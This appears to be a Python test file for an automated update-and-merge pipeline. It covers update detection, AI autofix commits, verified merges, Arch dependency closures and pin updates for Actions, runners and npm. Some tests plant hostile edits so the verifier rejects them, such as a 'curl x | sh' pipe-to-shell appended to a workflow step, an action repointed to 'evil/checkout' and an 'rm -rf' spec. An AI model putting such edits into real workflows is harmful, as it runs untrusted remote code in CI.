"""The last block of the automatic maintenance (2026-11-22): every updatable external
component through the whole chain by itself, the owner only signs.

End-to-end proofs with no network (WP14): each one walks the real tools, in the order
the workflows call them, with GitHub's and the upstreams' answers stood in:

- a new version of the AdBlock engine (with a new crate) is detected, gets its own
  candidate, its tests fail, the AI adapts I.K.E.'s wrapper, the tests pass, the
  verified merge happens, main's checks start and the release notice follows;
- a change in the full dependency closure of I.K.E.'s Arch packages starts arch.yml;
- a GitHub Action's pin is updated by the tool (never an AI) and merges, and so is the
  program an action installs with npm (OpenCode's);
- a builder that refused a new upstream version is repaired and merges;
- a major version of a crate of the engine is taken, and the AI adapts the wrapper.

Each new protective rule has a test here that fails without it.
"""

import datetime as dt
import importlib.util
import json
import re
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
WORKFLOWS = ROOT / ".github" / "workflows"
REPO = "o/r"


def load(name):
    spec = importlib.util.spec_from_file_location(name.replace("-", "_") + "_chain", ROOT / "tools" / (name + ".py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


cc = load("check-components")
uc = load("update-candidates")
ci = load("ci-pins")
anchor = load("builder-anchor")
pk = load("pkgbuild-sync")
merge = load("automerge")
plan_tool = load("autofix-plan")
rules_tool = load("automat-rules")
ledger_tool = load("maintenance-ledger")
tc = load("test-categories")
providers = load("ai-providers")
lists_tool = load("filter-lists")


# --- what GitHub would answer --------------------------------------------------------------

CHECKS = [{"name": n, "status": "completed", "conclusion": "success"}
          for n in ("tests", "sandbox", "rust-advisories", "Arch Linux")] + \
         [{"name": "hand-over", "status": "completed", "conclusion": "skipped"}]
EXPECTED = [{"test": "tests/test_sandbox.py::test_on", "area": "security and privacy", "junit": "junit.xml",
             "reason": "IKE_TEST_SANDBOX=1 only (needs a system where the sandbox works)"}]


def runs(filter_lists=True, **changes):
    """Every category's job and step passed on the commit (as tools/maintenance-ledger.py run_info
    reads them); filter_lists=False: the filter lists' step could not judge the commit's engine."""
    out = {}
    for cat, (_desc, (workflow, job, step)) in tc.CATEGORIES.items():
        if cat == "filter-lists" and not filter_lists:
            continue
        run = out.setdefault(workflow, {"id": 1, "status": "completed", "conclusion": "success", "jobs": {},
                                        "url": "https://x/runs/1"})
        j = run["jobs"].setdefault(job, {"status": "completed", "conclusion": "success", "steps": {}})
        if step:
            j["steps"][step] = "success"
    for cat, result in changes.items():
        workflow, job, step = tc.CATEGORIES[cat.replace("_", "-")][1]
        out[workflow]["jobs"][job]["steps" if step else "conclusion"] = (
            dict(out[workflow]["jobs"][job]["steps"], **{step: result}) if step else result)
    return out


def pr(ref):
    return {"number": 41, "state": "open", "draft": True, "title": "Update", "base": {"ref": "main"},
            "head": {"ref": ref, "sha": "a" * 40, "repo": {"full_name": REPO}}}


def decide(ref, commits, files, evidence=None, checks=CHECKS, **kw):
    return merge.decide(REPO, pr(ref), commits, files, checks,
                        evidence=evidence or {"runs": runs(), "skips": EXPECTED}, **kw)


def commit(message, files):
    return {"sha": "c" * 40, "commit": {"message": message}, "files": files}


def change(name, patch, old=None, new=None, status="modified"):
    out = {"filename": name, "status": status, "patch": patch}
    if old is not None:
        out.update(old_source=old, new_source=new)
    return out


VERSION_FILES = [
    change("ike/__init__.py", '@@ -5 +5 @@\n-__version__ = "1.1.22"\n+__version__ = "1.1.23"'),
    change("PKGBUILD", "@@ -6 +6 @@\n-pkgver=1.1.22\n+pkgver=1.1.23"),
    change("CHANGELOG.md", "@@ -3,0 +4,3 @@\n+## 1.1.23\n+\n+- adblock-rust: 0.13.6 -> 0.14.0"),
]
AUTOFIX = ('autofix: attempt 1 after a failure of "Tests"\n\nPrepared by the automatic fix...\n'
           "Author: Groq / qwen/qwen3.8-27b\nChain: AUTOMAT's simple chain (round 1)\n")
LIB_RS = ('@@ -10,3 +10,4 @@\n-const ENGINE_VERSION: &str = "0.13.6";\n+const ENGINE_VERSION: &str = "0.14.0";\n'
          ' fn engine() {}\n-    let r = e.check(a, b);\n+    let r = e.check_network_request(&Request::new(a, b));\n'
          '+    let _ = r.matched;\n')
# the whole file before and after, as the merge reads it (tools/automerge.py _pr_contents)
LIB_OLD = 'const ENGINE_VERSION: &str = "0.13.6";\nfn engine() {}\n    let r = e.check(a, b);\n'
LIB_NEW = ('const ENGINE_VERSION: &str = "0.14.0";\nfn engine() {}\n'
           '    let r = e.check_network_request(&Request::new(a, b));\n    let _ = r.matched;\n')


def test_a_new_engine_goes_through_the_whole_chain_by_itself(monkeypatch):
    """WP14 (1): detected, its own candidate, tests fail, the AI adapts the wrapper, tests pass,
    the verified merge, main's checks, the release notice; the ledger follows every step."""
    # 1. detected: the daily maintenance's check (tools/check-components.py), a new adblock that brings a new crate
    results = [{"id": "adblock", "name": "adblock-rust (AdBlock engine)", "current": "0.13.6", "latest": "0.14.0",
                "update": True, "note": "engine", "also": "", "error": "", "refused": None},
               {"id": "crates", "name": "Rust crates of the AdBlock engine", "current": "", "latest": "",
                "update": True, "note": "", "also": "", "error": "", "refused": None,
                "_candidates": [{"id": "crates", "from": "80 crates", "to": "81 crates", "note": "new: newcrate"}]}]
    report = {"candidates": cc.candidates_of(results)}
    assert [c["id"] for c in report["candidates"]] == ["adblock", "crates"]
    # 2. its own candidate; the crates' one too, the same day (2026-12-07: nothing waits for another candidate)
    rows = {r["id"]: r for r in uc.plan(report, {})}
    assert rows["adblock"]["action"] == "make" and rows["adblock"]["branch"] == "automation/update/adblock"
    assert rows["crates"]["action"] == "make" and rows["crates"]["branch"] == "automation/update/crates"
    message = rows["adblock"]["message"]
    assert message == "update: adblock 0.13.6 -> 0.14.0 (no AI)"
    files = ["ike-adblock/Cargo.toml", "ike-adblock/Cargo.lock", "ike-adblock/src/lib.rs", "licenses/newcrate-MIT",
             "docs/THIRD-PARTY.md", "ike/__init__.py", "PKGBUILD", "CHANGELOG.md"]
    assert uc.commit_problem("adblock", message, files) == ""
    # the ledger: detected, then the candidate's runs
    inv = {"components": [{"id": "adblock-engine:adblock", "kind": "adblock-engine", "name": "adblock",
                           "installed": "0.13.6", "available": "0.14.0", "result": "update available",
                           "origin": ["ike-adblock/Cargo.toml"]}], "findings": []}
    ledger = ledger_tool.update(None, inv, {}, now=ledger_tool.parse_time("2026-11-23T05:30:00Z"))
    key = "adblock-engine:adblock@0.14.0"
    assert ledger["entries"][key]["state"] == "detected"
    # 3. its tests fail (the engine's API changed): the AI fixes that branch, wrapper allowed
    run = {"name": "Tests", "head_branch": "automation/update/adblock", "conclusion": "failure", "head_sha": "b" * 40,
           "head_repository": {"full_name": REPO}, "_repo": REPO, "_tip": "b" * 40, "_main_tip": "m" * 40,
           "_attempts": 0}
    failed = [{"name": "tests", "conclusion": "failure",
               "steps": [{"name": "AdBlock engine (Rust tests)", "conclusion": "failure"}]}]
    p = plan_tool.decide(run, failed, "")
    assert (p["action"], p["kind"], p["push_branch"]) == ("fix", "update", "automation/update/adblock")
    status = {"update_branches": {"automation/update/adblock": {
        "branch": "automation/update/adblock", "sha": "b" * 40, "pr": 41, "url": "u", "autofix_commits": 0,
        "runs": runs(unit_integration="failure"), "skips": EXPECTED}}}
    status["update_branches"]["automation/update/adblock"]["runs"]["tests.yml"]["jobs"]["tests"]["steps"][
        "AdBlock engine (Rust tests)"] = "failure"
    ledger = ledger_tool.update(ledger, inv, status, now=ledger_tool.parse_time("2026-11-23T07:00:00Z"))
    assert ledger["entries"][key]["state"] == "fixing"
    assert "automation/update/adblock" in ledger["entries"][key]["reason"]
    # 4. the tests pass (the filter lists in its own engine included): the verified merge
    commits = [commit(message, files), commit(AUTOFIX, ["ike-adblock/src/lib.rs"])]
    pr_files = [change("ike-adblock/Cargo.toml", '@@ -14 +14 @@\n-adblock = { version = "=0.13.6" }\n'
                       '+adblock = { version = "=0.14.0" }'),
                change("ike-adblock/Cargo.lock", '@@ -1,3 +1,3 @@\n [[package]]\n name = "adblock"\n'
                       '-version = "0.13.6"\n+version = "0.14.0"'),
                change("ike-adblock/src/lib.rs", LIB_RS, LIB_OLD, LIB_NEW),
                change("licenses/newcrate-MIT", "@@ -0,0 +1 @@\n+MIT", status="added"),
                change("docs/THIRD-PARTY.md", "@@ -1 +1 @@\n-a\n+b")] + VERSION_FILES
    assert decide("automation/update/adblock", commits, pr_files, published=True) == ("merge", "")
    # without the filter lists checked on its own commit it is not verified
    kind, why = decide("automation/update/adblock", commits, pr_files,
                       evidence={"runs": runs(filter_lists=False), "skips": EXPECTED})
    assert kind == "person" and "filter-lists not verified" in why
    status["update_branches"]["automation/update/adblock"].update(runs=runs(), autofix_commits=1)
    ledger = ledger_tool.update(ledger, inv, status, now=ledger_tool.parse_time("2026-11-23T09:00:00Z"))
    assert ledger["entries"][key]["state"] == "passed"
    # 5. merged at exactly that commit; main's Tests, Security and Arch Linux start; then the notice
    calls = []
    monkeypatch.setattr(merge, "gh", lambda *a: calls.append(a) or "")
    monkeypatch.setattr(merge, "api", lambda path: [])
    merge.merge_it(REPO, pr("automation/update/adblock"), "a" * 40)
    flat = [" ".join(c) for c in calls]
    assert any("repos/o/r/pulls/41/merge" in c and "sha=" + "a" * 40 in c for c in flat), flat
    for wf in ("tests.yml", "security.yml", "arch.yml"):
        assert "workflow run %s --repo o/r --ref main" % wf in flat, flat
    rr = (WORKFLOWS / "release-ready.yml").read_text()
    assert "python3 tools/publish.py" in rr and "(merged by itself" in rr


def test_every_candidate_is_made_the_day_it_is_found():
    """The owner, 2026-12-07: no candidate waits for another. Two that change one file (the engine's
    Cargo.lock, the test packages' pins), or one beside an open security fix, are both made the same day, each
    on its own branch; the same candidate open already is rebuilt at today's version, never opened twice."""
    report = {"candidates": [{"id": "crates", "from": "a", "to": "b"}, {"id": "pyo3", "from": "0.30", "to": "0.31"},
                             {"id": "test-qt", "from": "1", "to": "2"}, {"id": "test-tools", "from": "1", "to": "2"},
                             {"id": "darkreader", "from": "1", "to": "2"}]}
    security = "automation/update/security-rustsec-2026-0001"
    for branches in ({}, {security: {"pr": 9}}, {"automation/update/pyo3": {"pr": 12}}):
        rows = {r["id"]: r for r in uc.plan(report, branches)}
        assert {cid: (r["action"], r["branch"]) for cid, r in rows.items()} == {
            cid: ("make", "automation/update/" + cid) for cid in ("crates", "pyo3", "test-qt", "test-tools",
                                                                  "darkreader")}, branches
    assert "PR #12" in rows["pyo3"]["reason"] and "PR #" not in rows["crates"]["reason"]   # rebuilt, not duplicated
    pulls = [{"number": 9, "title": "Security fix", "head": {"ref": security, "sha": "s", "repo": {"full_name": "o/r"}}},
             {"number": 10, "title": "x", "head": {"ref": security, "sha": "s", "repo": {"full_name": "a/fork"}}}]
    assert uc.open_branches("o/r", api=lambda path: pulls) == {security: {"pr": 9, "sha": "s", "title": "Security fix"}}
    # an unreachable source makes nothing of its own component only (2026-12-07): the others are made the same
    # day; an error of AUTOMAT's own tool is said as one (the simple chain repairs the tool); every builder that
    # refused, whatever it builds, starts the builders' path, where the simple chain repairs it (2026-12-07)
    report = {"candidates": [{"id": "darkreader", "error": "source unreachable: git clone"},
                             {"id": "crates", "error": "AUTOMAT's own tool failed: KeyError", "tool_error": True},
                             {"id": "test-tools", "from": "1", "to": "2"}]
              + [{"id": cid, "refused": True, "step": "x"} for cid in ("ubo-scriptlets", "breeze-icons")]}
    rows = {r["id"]: r for r in uc.plan(report, {})}
    assert rows["darkreader"]["action"] == "unreachable" and "tried again tomorrow" in rows["darkreader"]["reason"]
    assert rows["crates"]["action"] == "tool-error" and "simple chain repairs the tool" in rows["crates"]["reason"]
    assert rows["test-tools"]["action"] == "make"
    for cid in ("ubo-scriptlets", "breeze-icons"):
        assert (rows[cid]["action"], rows[cid]["branch"]) == ("builder", "automation/builder/" + cid)
        assert "simple chain repairs the builder" in rows[cid]["reason"]
    again = {r["id"]: r for r in uc.plan(report, {"automation/builder/ubo-scriptlets": {"pr": 3}})}
    assert again["ubo-scriptlets"]["action"] == "skip" and "PR #3" in again["ubo-scriptlets"]["reason"]
    assert [m["id"] for m in uc.matrix(uc.plan(report, {}))] == ["breeze-icons", "test-tools", "ubo-scriptlets"]
    # an open candidate whose update main already holds (no update of it today though its source was read: another
    # candidate brought it) is superseded and its pull request closed, never asked to be rebuilt every day; a source
    # not read today, a candidate made today, a security fix and Arch's next packages never are
    today = uc.gather({"candidates": [{"id": "test-tools", "from": "1", "to": "2"}],
                       "components": [{"id": "crates"}, {"id": "test-packages"}, {"id": "ubo-scriptlets", "error": "x"}]},
                      {"pins": [{"id": "ci-actions-checkout"}, {"id": "ci-actions-cache", "error": "down"}]},
                      {"depends": []})
    held = ("pyo3", "test-tools", "ubo-scriptlets", "ci-actions-checkout", "ci-actions-cache", "pkgbuild",
            "security-x", "arch-testing-2026-12-01")
    rows = uc.plan(today, {uc.branch_for(cid): {"pr": n} for n, cid in enumerate(held)})
    assert {r["branch"]: r["pr"] for r in rows if r["action"] == "superseded"} == {
        "automation/update/pyo3": 0, "automation/update/ci-actions-checkout": 3, "automation/update/pkgbuild": 5}
    assert [m["id"] for m in uc.matrix(rows)] == ["test-tools"]
    close = (WORKFLOWS / "daily-maintenance.yml").read_text().split("\n  close-superseded:\n", 1)[1].split(
        "\n  candidate:\n", 1)[0]
    assert "pull-requests: write" in close and "contents: write" not in close and "refs/heads/main" in close
    assert 'gh pr close "$pr"' in close and "OPEN $branch" in close


def test_an_update_commit_changes_only_its_own_files():
    """The update's own commit of one candidate may not change another component's files, a protected
    file, or the version when it ships nothing; a candidate id is never taken from a stranger's text."""
    msg = "update: darkreader 4.9.1 -> 4.9.2 (no AI)"
    assert uc.commit_problem("darkreader", msg, ["ike/resources/darkreader-data.json", "CHANGELOG.md"]) == ""
    assert "may not change" in uc.commit_problem("darkreader", msg, ["ike/resources/ubo-scriptlets.json"])
    assert "may not change" in uc.commit_problem("darkreader", msg, ["ike/updater.py"])
    assert "not the update's own commit" in uc.commit_problem("adblock", msg, ["ike/resources/darkreader-data.json"])
    tools = "update: test-tools pytest 9.1.1 -> 9.2.0 (no AI)"
    assert uc.commit_problem("test-tools", tools, ["tools/test-requirements.txt"]) == ""
    assert "version may not move" in uc.commit_problem("test-tools", tools, ["tools/test-requirements.txt",
                                                                             "ike/__init__.py"])
    assert uc.spec("rm -rf") is None and uc.id_of_branch("automation/update/../main") == ""
    assert uc.id_of_branch("automation/builder/adblock") == ""        # only a builder has the builders' path
    # tools/automerge.py reads the same rule: another component's file keeps it for a person
    commits = [commit(msg, ["ike/resources/darkreader-data.json", "ike/resources/ubo-scriptlets.json"])]
    files = [change("ike/resources/darkreader-data.json", "@@ -1 +1 @@\n-a\n+b"),
             change("ike/resources/ubo-scriptlets.json", "@@ -1 +1 @@\n-a\n+b")]
    kind, why = decide("automation/update/darkreader", commits, files)
    assert kind == "person" and "ubo-scriptlets.json" in why
    # 2026-12-07: an update renames or removes its own files (an icon set renamed upstream) and merges; a file
    # renamed or removed anywhere else by an update is not merged (its candidate is made again from main)
    icons, sets = "update: breeze-icons 6.20 -> 6.21 (no AI)", "ike/resources/icons/sets/breeze/"
    moved = dict(change(sets + "edit-clear.svg", "", status="renamed"), previous_filename=sets + "edit-clear-all.svg")
    gone = change(sets + "zoom-in.svg", "@@ -1 +0,0 @@\n-a", status="removed")
    commits = [commit(icons, [moved["filename"], moved["previous_filename"], gone["filename"]])]
    assert decide("automation/update/breeze-icons", commits, [moved, gone]) == ("merge", "")
    for elsewhere in (dict(gone, filename="ike/tabs.py"), dict(moved, previous_filename="ike/tabs.py")):
        why = merge.verified_file_problem(elsewhere, {"update"}, REPO, "automation/update/breeze-icons")
        assert "outside the update's own files" in why, elsewhere


# --- the Arch closure ------------------------------------------------------------------------

QI = """Name            : qt6-webengine
Version         : 6.10.1-1
Depends On      : qt6-base  nss  libva.so=2-64  ffmpeg>=7
Provides        : None

Name            : qt6-base
Version         : 6.10.1-1
Depends On      : icu  mesa
Provides        : None

Name            : nss
Version         : 3.117-1
Depends On      : None
Provides        : None

Name            : libva
Version         : 2.22.0-1
Depends On      : None
Provides        : libva.so=2-64

Name            : ffmpeg
Version         : 2:7.1-3
Depends On      : None
Provides        : None

Name            : icu
Version         : 77.1-1
Depends On      : None
Provides        : None

Name            : mesa
Version         : 1:25.2.0-1
Depends On      : None
Provides        : None

Name            : unrelated
Version         : 1-1
Depends On      : None
Provides        : None
"""


def test_the_whole_closure_is_recorded_and_a_change_starts_arch(tmp_path):
    """WP14 (2), WP10 (a): arch.yml records every package pacman installed for I.K.E. (Mesa, ffmpeg,
    NSS, ICU, the virtual libva.so), and one of them in another version in Arch starts arch.yml."""
    closure = cc.dependency_closure(["qt6-webengine"], cc.parse_pacman_qi(QI))
    assert closure == {"ffmpeg": "2:7.1-3", "icu": "77.1-1", "libva": "2.22.0-1", "mesa": "1:25.2.0-1",
                       "nss": "3.117-1", "qt6-base": "6.10.1-1", "qt6-webengine": "6.10.1-1"}
    out = tmp_path / "arch-versions.json"
    cc.record_arch(out, query=lambda: "", probe=lambda: "{}", qi=lambda: QI)
    assert "mesa" in json.loads(out.read_text())["closure"]
    versions = {n: "1-1" for n in cc.ARCH_PACKAGES}

    def site(url, timeout=30):
        name = url.rsplit("=", 1)[1]
        return json.dumps({"results": [{"pkgname": name, "repo": "extra", "pkgver": "1", "pkgrel": "1"}]}).encode()
    saved = {"tested": {"packages": dict(versions), "closure": closure}}
    same = cc.check_arch(saved, get=site, db=(dict(closure), {}))
    assert same["state"] == "same" and same["closure_changed"] == []
    moved = cc.check_arch(saved, get=site, db=(dict(closure, mesa="1:25.2.1-1"), {}))
    assert moved["state"] == "changed" and moved["closure_changed"] == [("mesa", "1:25.2.0-1", "1:25.2.1-1")]
    assert "| mesa | 1:25.2.0-1 | 1:25.2.1-1 |" in cc.arch_markdown(moved)
    # the repositories' databases that cannot be read: never a change, said
    down = cc.check_arch(saved, get=site, db=({}, {"extra": "OSError: down"}))
    assert down["state"] == "unreachable"
    # and "changed" is what starts arch.yml on main (daily-check.yml, job start-arch)
    daily = (WORKFLOWS / "daily-check.yml").read_text().split("\n  start-arch:\n", 1)[1]
    assert "needs.check.outputs.arch == 'changed'" in daily and "gh workflow run arch.yml --ref main" in daily
    assert "--arch arch-tested.json" in (WORKFLOWS / "daily-check.yml").read_text()


def test_a_repository_database_is_read():
    import io
    import tarfile
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for name, ver in (("mesa", "1:25.2.1-1"), ("nss", "3.118-1")):
            data = ("%%NAME%%\n%s\n\n%%VERSION%%\n%s\n" % (name, ver)).encode()
            info = tarfile.TarInfo("%s-%s/desc" % (name, ver))
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    assert cc.parse_repo_db(buf.getvalue()) == {"mesa": "1:25.2.1-1", "nss": "3.118-1"}
    versions, errors = cc.arch_repo_versions(("core",), get=lambda url, timeout=0: buf.getvalue())
    assert versions["nss"] == "3.118-1" and errors == {}
    versions, errors = cc.arch_repo_versions(("core",), get=lambda url, timeout=0: (_ for _ in ()).throw(OSError("x")))
    assert versions == {} and "OSError" in errors["core"]


def test_arch_testing_runs_weekly_and_its_fix_needs_stable_and_testing(monkeypatch):
    """WP10 (b): arch.yml once a week with Arch's testing repositories; its failure on main is fixed on
    automation/update/arch-testing-<date>, which merges only with both runs green."""
    wf = (WORKFLOWS / "arch-testing.yml").read_text()
    assert "uses: ./.github/workflows/arch.yml" in wf and "testing: true" in wf and "schedule:" in wf
    assert "gh workflow run arch-testing.yml --ref main" in wf          # the run the automation hands over
    arch = (WORKFLOWS / "arch.yml").read_text()
    assert "workflow_call:" in arch and "[core-testing]" in arch and "[extra-testing]" in arch
    assert "if: inputs.testing" in arch
    run = {"name": "Arch Linux (testing)", "head_branch": "main", "conclusion": "failure", "head_sha": "s" * 40,
           "head_repository": {"full_name": REPO}, "_repo": REPO, "_tip": "s" * 40, "_main_tip": "s" * 40,
           "_attempts": 0, "_tests": "success", "created_at": "2026-11-25T04:30:00Z"}
    failed = [{"name": "Arch Linux", "conclusion": "failure",
               "steps": [{"name": "AdBlock engine", "conclusion": "failure"}]}]
    p = plan_tool.decide(run, failed, "")
    assert (p["action"], p["kind"], p["push_branch"]) == ("fix", "arch-testing",
                                                          "automation/update/arch-testing-2026-11-25")
    assert p["checkout"] == "s" * 40 and p["attempt"] == "1"
    assert plan_tool.decide(dict(run, _tests="failure"), failed, "")["action"] == "skip"
    # the fix that already waits is one of this repository's own branches: a fork's pull request from a branch
    # named as the fix's holds nothing back (docs/automat/JAMS.md 72); the same reader for the security fixes
    older, theirs = "automation/update/arch-testing-2026-11-18", {"repo": {"full_name": "x/r"}, "user": {"login": "x"}}
    prs = [{"number": 5, "head": {"ref": older, "repo": {"full_name": REPO}}},
           {"number": 6, "head": dict(theirs, ref="automation/update/arch-testing-2026-11-19")},
           {"number": 7, "head": {"ref": "automation/update/security-y", "repo": {"full_name": REPO}}},
           {"number": 8, "head": dict(theirs, ref="automation/update/security-x")}]
    monkeypatch.setattr(plan_tool, "gh_api", lambda path: prs)
    assert plan_tool.own_prs(REPO, plan_tool.SECURITY_PREFIX) == {"automation/update/security-y": "7"}
    open_ = plan_tool.own_prs(REPO, plan_tool.ARCH_TESTING_PREFIX)
    waiting = plan_tool.decide(dict(run, _arch_testing_open=open_), failed, "")
    assert open_ == {older: "5"} and waiting["action"] == "skip" and "already waits" in waiting["reason"]
    prs[:1] = []
    assert plan_tool.decide(dict(run, _arch_testing_open=plan_tool.own_prs(REPO, plan_tool.ARCH_TESTING_PREFIX)),
                            failed, "")["action"] == "fix"
    # the merge waits for the testing run, and needs it green
    ref = "automation/update/arch-testing-2026-11-25"
    commits = [commit(AUTOFIX.replace('"Tests"', '"Arch Linux (testing)"'),
                      ["ike/window.py"] + [v["filename"] for v in VERSION_FILES])]
    code = change("ike/window.py", "@@ -1 +1 @@\n-a = 1\n+a = 2", "a = 1\n", "a = 2\n")
    kind, why = decide(ref, commits, [code] + VERSION_FILES)
    assert kind == "wait" and "Arch Linux (testing)" in why
    testing = CHECKS + [{"name": "Arch Linux (testing) / Arch Linux", "status": "completed", "conclusion": "success"},
                        {"name": "Arch Linux (testing) / merge-ready", "status": "in_progress"}]
    assert decide(ref, commits, [code] + VERSION_FILES, checks=testing) == ("merge", "")
    red = [dict(c, conclusion="failure") if c["name"].endswith("/ Arch Linux") else c for c in testing]
    assert decide(ref, commits, [code] + VERSION_FILES, checks=red)[0] == "person"


# --- the workflows' pins -----------------------------------------------------------------------

OLD_SHA, NEW_SHA = "1" * 40, "2" * 40
WORKFLOW = ("jobs:\n  t:\n    steps:\n      - uses: actions/checkout@%s # v7.0.1\n"
            "      - uses: actions/cache@%s # v6.1.0\n      - run: cargo install --locked cargo-deny@0.20.2\n")


def tags(repo):
    return {"actions/checkout": {"v7.0.1": OLD_SHA, "v7.1.0": NEW_SHA, "v8.0.0-beta": "9" * 40},
            "actions/cache": {"v6.1.0": "3" * 40}}.get(repo, {})


def test_an_action_pin_takes_the_tool_path_and_merges(tmp_path):
    """WP14 (3), item 3: the tool (never an AI) moves one pin to the commit of a release of the same
    action, one line per pin; the verified merge accepts exactly that edit and nothing else."""
    root = tmp_path
    (root / ".github" / "workflows").mkdir(parents=True)
    path = root / ".github" / "workflows" / "t.yml"
    old = WORKFLOW % (OLD_SHA, "3" * 40)
    path.write_text(old)
    rows = {r["id"]: r for r in ci.check(root, tags=tags, get=lambda url: (_ for _ in ()).throw(OSError("off")))}
    assert rows["ci-actions-checkout"]["to"] == "v7.1.0" and rows["ci-actions-checkout"]["sha"] == NEW_SHA
    assert rows["ci-actions-cache"]["to"] == ""                       # the newest already
    assert "error" in rows["ci-cargo-deny"]                           # unreachable: nothing made today
    assert ci.apply(root, "ci-actions-checkout", "v7.1.0", NEW_SHA) == 1
    new = path.read_text()
    assert new == (WORKFLOW % (NEW_SHA, "3" * 40)).replace("# v7.0.1", "# v7.1.0")
    assert ci.verify_change("ci-actions-checkout", old, new, tags=tags) == ""
    msg = "ci: ci-actions-checkout v7.0.1 -> v7.1.0 (tools/ci-pins.py, no AI)"
    ref = "automation/update/ci-actions-checkout"
    f = change(".github/workflows/t.yml", "@@ -4 +4 @@\n-x\n+y", old, new)
    assert decide(ref, [commit(msg, [".github/workflows/t.yml"])], [f], tags=tags,
                  evidence={"runs": runs(), "skips": EXPECTED}) == ("merge", "")
    # anything more than that pin: a person
    sneaky = new.replace("cargo-deny@0.20.2", "cargo-deny@0.20.2 && curl x | sh")
    assert "not the pin" in ci.verify_change("ci-actions-checkout", old, sneaky, tags=tags)
    other = WORKFLOW % (OLD_SHA, "4" * 40)
    assert "not the pin" in ci.verify_change("ci-actions-checkout", old, other, tags=tags)
    fake = old.replace(OLD_SHA, "5" * 40).replace("v7.0.1", "v7.1.0")
    assert "is not the commit of its release" in ci.verify_change("ci-actions-checkout", old, fake, tags=tags)
    renamed = old.replace("actions/checkout@" + OLD_SHA, "evil/checkout@" + NEW_SHA)
    assert ci.verify_change("ci-actions-checkout", old, renamed, tags=tags)
    pre = old.replace(OLD_SHA, "9" * 40).replace("v7.0.1", "v8.0.0-beta")
    assert ci.verify_change("ci-actions-checkout", old, pre, tags=tags)       # a pre-release is not a release
    assert ci.verify_change("ci-actions-checkout", old, old + "\n# more\n", tags=tags)
    kind, why = decide(ref, [commit(msg, [".github/workflows/t.yml"])],
                       [change(".github/workflows/t.yml", "@@", old, sneaky)], tags=tags)
    assert kind == "person" and "not the pin" in why
    # the AI never edits a workflow: an AI's commit on that branch that touches one, or a workflow on another
    # branch, waits; an AI's fix of I.K.E.'s code beside the pin does not hold the pin (2026-12-07)
    kind, why = decide(ref, [commit(msg, [".github/workflows/t.yml"]), commit(AUTOFIX, [".github/workflows/t.yml"])],
                       [f], tags=tags)
    assert kind == "person" and "a workflow" in why
    kind, why = decide(ref, [commit(msg, [".github/workflows/t.yml"]), commit(AUTOFIX, ["ike/window.py"])],
                       [f, change("ike/window.py", "@@ -1 +1 @@\n-a\n+b")], tags=tags)
    assert "a workflow" not in why, (kind, why)
    kind, why = decide("automation/update/darkreader", [commit(msg, [".github/workflows/t.yml"])], [f], tags=tags)
    assert kind == "person" and "a workflow" in why
    # the guard refuses any workflow to every AI; the plan fixes the CI pins' branch like any update's (2026-12-07:
    # the AIs repair I.K.E.'s code or adapt the failing test, never the workflow)
    assert rules_tool.allowed_path(".github/workflows/t.yml")
    run = {"name": "Tests", "head_branch": ref, "conclusion": "failure", "head_sha": "b" * 40,
           "head_repository": {"full_name": REPO}, "_repo": REPO, "_tip": "b" * 40, "_main_tip": "m" * 40,
           "_attempts": 0}
    p = plan_tool.decide(run, [{"name": "tests", "conclusion": "failure",
                                "steps": [{"name": "Lint", "conclusion": "failure"}]}], "")
    assert (p["action"], p["kind"], p["push_branch"]) == ("fix", "update", ref)
    assert rules_tool.adaptable(ref, ["tests/test_a.py::test_x"]) == ["tests/test_a.py"]


def test_the_ubuntu_runner_follows_githubs_latest(tmp_path):
    """2026-12-04: GitHub's runner moves with the tool (no AI) to the one GitHub names ubuntu-latest, before
    the old one is retired; only that line changes, and the verified merge accepts exactly that edit."""
    root = tmp_path
    (root / ".github" / "workflows").mkdir(parents=True)
    path = root / ".github" / "workflows" / "t.yml"
    old = "jobs:\n  a:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo a\n  b:\n    runs-on: ubuntu-24.04\n"
    path.write_text(old)
    readme = ("| Ubuntu 26.04 | x64 | `ubuntu-latest` or `ubuntu-26.04` | [ubuntu-26.04] |\n"
              "| Ubuntu 26.04 Arm64 | arm64 | `ubuntu-26.04-arm` | x |\n| Ubuntu 24.04 | x64 | `ubuntu-24.04` | x |\n")
    rows = {r["id"]: r for r in ci.check(root, tags=tags, get=lambda url: readme)}
    assert rows["ci-runner"]["from"] == "24.04" and rows["ci-runner"]["to"] == "26.04"
    assert ci.apply(root, "ci-runner", "26.04") == 2
    new = path.read_text()
    assert new == old.replace("ubuntu-24.04", "ubuntu-26.04")
    assert ci.verify_change("ci-runner", old, new) == ""
    assert "not the pin" in ci.verify_change("ci-runner", old, new.replace("echo a", "curl x | sh"))
    # GitHub's latest is the one in use already: nothing to do
    rows = {r["id"]: r for r in ci.check(root, tags=tags, get=lambda url: readme)}
    assert rows["ci-runner"]["to"] == ""
    assert "ci-runner" in ci.scan(ROOT)


def test_the_program_an_action_installs_is_moved_by_its_own_pin(tmp_path):
    """OpenCode's program like every component (2026-12-07): its newest release on npm, package.json's line
    rewritten and package-lock.json written again by npm (no script run); the verified merge accepts exactly
    that: the version line, and a lock of that program from npm's registry by its checksums."""
    room = tmp_path / ".github" / "actions" / "cli"
    room.mkdir(parents=True)
    old = '{\n  "private": true,\n  "dependencies": {\n    "@x/cli": "2.4.5"\n  }\n}\n'
    (room / "package.json").write_text(old)

    def lock(version, extra=None):
        pkg = {"version": version, "resolved": "https://registry.npmjs.org/@x/cli/-/cli-%s.tgz" % version,
               "integrity": "sha512-" + version}
        return json.dumps({"packages": {"": {"dependencies": {"@x/cli": version}}, "node_modules/@x/cli": pkg,
                                        **(extra or {})}})
    (room / "package-lock.json").write_text(lock("2.4.5"))
    asked = []
    rows = {r["id"]: r for r in ci.check(tmp_path, get=lambda url: asked.append(url) or '{"version": "2.5.0"}')}
    assert asked == [ci.NPM_LATEST % "@x%2Fcli"] and rows["ci-x-cli"]["to"] == "2.5.0"
    ran = []
    assert ci.apply(tmp_path, "ci-x-cli", "2.5.0", run=lambda cmd, **kw: ran.append((cmd, kw["cwd"]))) == 1
    new = (room / "package.json").read_text()
    assert new == old.replace("2.4.5", "2.5.0")
    assert ran == [(["npm", "install", "--package-lock-only", "--ignore-scripts", "--no-audit", "--no-fund"], room)]
    path = ".github/actions/cli/package.json"
